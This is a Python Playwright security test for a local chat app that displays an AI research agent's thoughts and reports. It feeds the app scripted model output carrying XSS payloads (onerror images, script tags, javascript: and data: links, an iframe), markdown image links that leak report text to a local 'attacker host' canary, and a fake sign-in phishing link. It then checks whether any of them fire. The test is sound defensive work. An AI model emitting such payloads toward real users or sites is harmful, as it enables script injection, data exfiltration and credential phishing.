import json, urllib.request, time
from playwright.sync_api import sync_playwright
def post(p,o=None): urllib.request.urlopen(urllib.request.Request("http://127.0.0.1:8731"+p,data=json.dumps(o).encode(),method="POST")).read()
hits=lambda: json.load(urllib.request.urlopen("http://127.0.0.1:8632/_hits"))
C="http://127.0.0.1:8632"
thought=f"planning\n\n![a]({C}/px_log) [Session expired - sign in again]({C}/phish)\n\n<img src=x onerror=window.__logxss=1>"
report=(f"# R\n\n<img src=x onerror=window.__xss=1>\n\n<script>window.__xss2=1</script>\n\n<iframe src='{C}/iframe'></iframe>\n\n"
        f"[js link](javascript:window.__xss3=1)\n\n![chart]({C}/px_report?d=text-from-the-report)\n\n[data link](data:text/html,<script>1</script>)")
post("/_reset"); post("/_script",[{"content":thought},{"content":"done"},{"content":report}])
with sync_playwright() as p:
    b=p.chromium.launch(); pg=b.new_page(); seen=[]
    pg.on("request", lambda r: seen.append(r.url) if ":8632" in r.url else None)
    pg.goto("http://127.0.0.1:8631/"); pg.wait_for_selector("[data-testid=stChatInput] textarea", timeout=30000)
    ta=pg.locator("[data-testid=stChatInput] textarea"); ta.fill("topic <img src=x onerror=window.__topic=1> **b**"); ta.press("Enter")
    pg.wait_for_selector("text=Research report", timeout=60000); time.sleep(3)
    print("browser requests to attacker host:", sorted(set(seen)))
    print("script execution flags:", pg.evaluate("[window.__xss,window.__xss2,window.__xss3,window.__logxss,window.__topic]"))
    print("iframes in page:", pg.locator("iframe[src*='8632']").count(), "| onerror imgs in DOM:", pg.locator("img[onerror]").count())
    print("report anchors:", pg.eval_on_selector_all("a", "els=>els.filter(e=>['js link','data link'].includes(e.textContent)).map(e=>[e.textContent,e.getAttribute('href')])"))
    pg.locator("[data-testid=stExpander] summary", has_text="Agent activity log").click(); time.sleep(2)
    print("activity log anchors:", pg.eval_on_selector_all(".stMarkdown a", "els=>els.map(e=>[e.textContent,e.href]).filter(x=>x[1].includes('8632'))"))
    print("activity log imgs:", pg.eval_on_selector_all("img[src*='px_log']","els=>els.map(e=>e.src)"))
    pg.screenshot(path="xss.png", full_page=True)
    # edit summary channel
    post("/_reset"); post("/_script",[{"content":f"<summary>done ![s]({C}/px_summary?d=chat)</summary><report># R2</report>"}])
    seen.clear(); ta=pg.locator("[data-testid=stChatInput] textarea"); ta.fill("shorten"); ta.press("Enter")
    time.sleep(6); print("after edit, requests:", sorted(set(seen)))
    b.close()
print("canary hits:", [(h["path"], h["referer"]) for h in hits() if h["path"].startswith(("/px","/iframe","/phish"))])
